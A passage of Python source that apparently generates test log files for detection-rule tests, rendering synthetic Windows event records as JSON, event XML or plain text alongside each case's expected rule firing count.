    """(name, rule, expected count, format, blob, events as written) for every test file. Each also holds one unrelated event."""
    start = dt.datetime(2024, 1, 2, 11, 58)
    for number, c in enumerate(CASES):
        for fmt in c["formats"]:
            if fmt == "text" and c["eid"] not in TEXT:
                raise ValueError(f"no text template for {c['eid']}")
            rows = list(zip(c["events"], c["seconds"] or [0] * len(c["events"])))
            blob = "".join(render(fmt, c["channel"], c["provider"], c["eid"], data, start + dt.timedelta(seconds=s), i + 1) for i, (data, s) in enumerate(rows))
            blob += render(fmt, SECURITY, PROVIDER[SECURITY], 4634, {}, start, 999)
            written = [(c["channel"], c["provider"], c["eid"], i + 1, start + dt.timedelta(seconds=s), data) for i, (data, s) in enumerate(rows)]
            yield f"{number:03d}-{fmt}", c["rule"], int(c["fires"]), fmt, blob.encode("utf-8"), written + [(SECURITY, PROVIDER[SECURITY], 4634, 999, start, {})]


def render(fmt, channel, provider, eid, data, when, record):
    if fmt == "json":
        return json.dumps({"EventTime": f"{when:%Y-%m-%d %H:%M:%S}", "Channel": channel, "SourceName": provider, "EventID": eid, "Hostname": "PC1", "RecordNumber": record, **data}) + "\n"
    if fmt == "xml":
        fields = "".join(f"<Data Name={quoteattr(k)}>{escape(v)}</Data>" for k, v in data.items())
        return (f"<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='{provider}'/><EventID>{eid}</EventID>"
                f"<TimeCreated SystemTime='{when:%Y-%m-%dT%H:%M:%S}.123456700Z'/><EventRecordID>{record}</EventRecordID><Channel>{channel}</Channel>"
                f"<Computer>PC1</Computer></System><EventData>{fields}</EventData></Event>\n")
    message = TEXT[eid].format_map(data) if eid in TEXT else "An account was logged off."
    head = f"{when:%m/%d/%Y %I:%M:%S %p}\nLogName={channel}\nSourceName={provider}\nEventCode={eid}\nEventType=0\nComputerName=PC1\nRecordNumber={record}\nMessage="
    return (head + message + "\n").replace("\n", "\r\n")
